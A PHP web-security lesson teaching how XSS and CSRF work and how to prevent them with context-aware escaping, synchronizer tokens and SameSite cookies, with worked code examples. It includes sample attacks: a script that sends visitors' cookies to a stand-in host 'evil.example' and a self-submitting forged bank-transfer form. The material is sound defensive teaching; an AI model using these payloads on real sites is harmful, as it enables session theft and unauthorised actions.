## Learning objectives

By the end of this lesson you will be able to:

- explain how cross-site scripting (XSS) happens and why it is so damaging,
- escape output correctly for HTML text, HTML attributes, URLs and inline JavaScript,
- explain cross-site request forgery (CSRF) and protect forms with synchronizer tokens and `SameSite` cookies.

## Cross-site scripting (XSS)

XSS happens when data that came from a user is placed into a page without escaping, so the browser treats it as
code. Imagine a comment form that stores this text:

```html
<script>fetch('https://evil.example/steal?c=' + document.cookie)</script>
```

If the comment page prints it with `echo $comment;`, every visitor's browser runs the script in the context of
your site. The script can read the page, perform actions as the visitor, or show a fake login form.

| Type | Where the payload lives |
|---|---|
| **Stored** | Saved in your database (comments, profile names) and shown to other users |
| **Reflected** | In the current request, e.g. `search.php?q=<script>...` printed back on the results page |
| **DOM-based** | Created entirely in the browser by JavaScript that copies URL data into the page |

### Escape on output, for the right context

The rule is: **store the original data, escape it at the moment you print it**, using an escaping function for
the exact place it goes. There is no single "make it safe" function.

| Context | Example | Use |
|---|---|---|
| HTML text | `<p>HERE</p>` | `htmlspecialchars($v, ENT_QUOTES \| ENT_SUBSTITUTE, 'UTF-8')` |
| Quoted HTML attribute | `<input value="HERE">` | the same `htmlspecialchars(...)`; always quote attributes |
| URL parameter | `href="/search?q=HERE"` | `rawurlencode($v)`, then `htmlspecialchars` for the attribute |
| Whole URL from a user | `href="HERE"` | allow only `http`/`https` schemes, then `htmlspecialchars` |
| JavaScript data | `<script>const d = HERE;</script>` | `json_encode($v, JSON_HEX_TAG \| JSON_HEX_AMP \| JSON_HEX_APOS \| JSON_HEX_QUOT)` |

`htmlspecialchars()` converts `&`, `<`, `>`, `"` and, with `ENT_QUOTES`, `'` into entities. `ENT_SUBSTITUTE`
replaces invalid UTF-8 instead of returning an empty string. Since PHP 8.1 `ENT_QUOTES | ENT_SUBSTITUTE` is
the default, but writing it out documents your intent and protects code that runs on older versions.

Most projects define a tiny helper, usually called `e()`, and use it everywhere a value is printed. Template
engines such as Twig or Blade escape automatically for the same reason.

A **Content-Security-Policy** header (Lesson 4) is a second layer: even if an escaping mistake slips through, a
strict policy can stop inline scripts from running.

## Cross-site request forgery (CSRF)

Browsers automatically attach cookies to requests for a site, even when the request is started by **another**
site. If a user is logged in to your bank and visits a malicious page containing

```html
<form action="https://bank.example/transfer" method="post">
  <input type="hidden" name="to" value="attacker"><input type="hidden" name="amount" value="5000">
</form>
<script>document.forms[0].submit();</script>
```

the browser sends the user's session cookie with the forged request. The server sees a logged-in user asking
for a transfer. That is CSRF: the attacker cannot read the response, but the action still happens.

### Defences

1. **Synchronizer token.** When rendering a form, put a random secret token in a hidden field and also in the
   user's session. On submission, compare them with `hash_equals()`. The attacker's page cannot read your
   page, so it cannot know the token.
2. **`SameSite` cookies.** `SameSite=Lax` (the default in modern browsers) stops cookies being sent on most
   cross-site POST requests; `Strict` stops them on all cross-site requests. Use it as a second layer, not as
   the only defence.
3. **Use the right HTTP method.** Never change state on a `GET` request (`delete.php?id=5`), because links and
   images can trigger GETs from anywhere.

```php
<form method="post" action="/transfer">
    <input type="hidden" name="csrf_token" value="<?= e($_SESSION['csrf_token']) ?>">
    ...
</form>
```

## Common mistakes

- Escaping on input (`htmlspecialchars()` before saving) and then printing the data in a JSON API or a CSV
  file, where the entities are wrong; or escaping twice and showing `&amp;amp;`.
- Unquoted attributes: `<input value=<?= e($v) ?>>`. A space in the value starts a new attribute.
- Putting user data inside `<script>` with `htmlspecialchars()` instead of `json_encode()`.
- Trusting `strip_tags()` as an XSS defence; it is not designed for that.
- Checking the CSRF token with `==`, or accepting the request when the token field is missing.
- Using the same CSRF token in a URL, where it ends up in logs and `Referer` headers.

#### Example: Context-aware output escaping

```php
<?php
declare(strict_types=1);

function e(string $value): string
{
    return htmlspecialchars($value, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}

function safe_url(string $url): string
{
    $scheme = strtolower((string) parse_url($url, PHP_URL_SCHEME));
    return in_array($scheme, ['http', 'https'], true) ? $url : '#';
}

$comment = '<script>alert("hacked")</script>';
$name = "O'Brien & Sons";
$attribute = '" onmouseover="alert(1)';
$search = 'fish & chips';
$note = '</script><b>bold</b>';

echo '<p>' . e($comment) . '</p>' . PHP_EOL;
echo '<p>' . e($name) . '</p>' . PHP_EOL;
echo '<input value="' . e($attribute) . '">' . PHP_EOL;
echo '<a href="/search?q=' . e(rawurlencode($search)) . '">search</a>' . PHP_EOL;
echo '<script>const data = '
    . json_encode(['note' => $note], JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT)
    . ';</script>' . PHP_EOL;
echo '<a href="' . e(safe_url('https://example.com/docs?a=1&b=2')) . '">docs</a>' . PHP_EOL;
echo '<a href="' . e(safe_url('JavaScript:alert(1)')) . '">profile</a>' . PHP_EOL;
```

Expected output:

```text
<p>&lt;script&gt;alert(&quot;hacked&quot;)&lt;/script&gt;</p>
<p>O&#039;Brien &amp; Sons</p>
<input value="&quot; onmouseover=&quot;alert(1)">
<a href="/search?q=fish%20%26%20chips">search</a>
<script>const data = {"note":"\u003C\/script\u003E\u003Cb\u003Ebold\u003C\/b\u003E"};</script>
<a href="https://example.com/docs?a=1&amp;b=2">docs</a>
<a href="#">profile</a>
```

- `e()` wraps `htmlspecialchars()` with explicit flags and encoding. The script tag becomes harmless text:
  `<` turns into `&lt;`, `"` into `&quot;`.
- `O'Brien & Sons` shows that `'` becomes `&#039;` and `&` becomes `&amp;`.
- The attribute attack tries to close `value="` and add an event handler. Escaped quotes keep everything inside
  the attribute value.
- `rawurlencode()` turns the space into `%20` and `&` into `%26`, so the search term stays one parameter.
- Inside `<script>`, `json_encode()` with the `JSON_HEX_*` flags writes `<`, `>`, `&`, `'` and `"` as `\u003C`
  style escapes, so `</script>` cannot end the script block early. `json_encode()` also escapes `/` as `\/`.
- `safe_url()` only lets `http` and `https` URLs through. `JavaScript:` (any letter case) becomes `#`. The good
  URL is still passed through `e()`, which turns its `&` into `&amp;`, the correct form inside an attribute.

#### Example: CSRF synchronizer tokens

```php
<?php
declare(strict_types=1);

function csrf_token(array &$session): string
{
    if (!isset($session['csrf_token'])) {
        $session['csrf_token'] = bin2hex(random_bytes(32));
    }
    return $session['csrf_token'];
}

function csrf_valid(array $session, array $post): bool
{
    $sent = $post['csrf_token'] ?? null;
    return is_string($sent)
        && isset($session['csrf_token'])
        && hash_equals($session['csrf_token'], $sent);
}

function handle_transfer(array $session, array $post): string
{
    if (!csrf_valid($session, $post)) {
        return '403 Forbidden: invalid CSRF token';
    }
    return '200 OK: transferred ' . (int) $post['amount'];
}

$session = [];                       // stands in for $_SESSION
$token = csrf_token($session);
echo 'Token length: ' . strlen($token) . PHP_EOL;
echo 'Same token for the next form: ' . var_export(csrf_token($session) === $token, true) . PHP_EOL;

echo 'Genuine form:   ' . handle_transfer($session, ['amount' => '50', 'csrf_token' => $token]) . PHP_EOL;
echo 'No token:       ' . handle_transfer($session, ['amount' => '5000']) . PHP_EOL;
echo 'Guessed token:  ' . handle_transfer($session, ['amount' => '5000', 'csrf_token' => str_repeat('a', 64)]) . PHP_EOL;
echo 'Array injected: ' . handle_transfer($session, ['amount' => '5000', 'csrf_token' => ['x']]) . PHP_EOL;
echo 'Other session:  ' . handle_transfer([], ['amount' => '5000', 'csrf_token' => $token]) . PHP_EOL;
```

Expected output:

```text
Token length: 64
Same token for the next form: true
Genuine form:   200 OK: transferred 50
No token:       403 Forbidden: invalid CSRF token
Guessed token:  403 Forbidden: invalid CSRF token
Array injected: 403 Forbidden: invalid CSRF token
Other session:  403 Forbidden: invalid CSRF token
```

- `$session` simulates `$_SESSION`, and the arrays passed to `handle_transfer()` simulate `$_POST`, so the logic
  runs on the command line. In a real page you would call `csrf_token($_SESSION)`.
- `csrf_token()` takes the session **by reference** (`&$session`) so it can store a new token. One token per
  session is enough for most applications; it is reused for every form.
- `csrf_valid()` refuses a missing token, a token that is not a string (a crafted `csrf_token[]=x` request makes
  PHP build an array), and a session without a token. Only then does it call `hash_equals()`, which requires two
  strings and compares in constant time.
- The last line simulates a forged request from another site arriving with a different session: the session has
  no matching token, so it is refused.
- `(int) $post['amount']` converts the posted string; real code would validate the amount properly (Lesson 4).
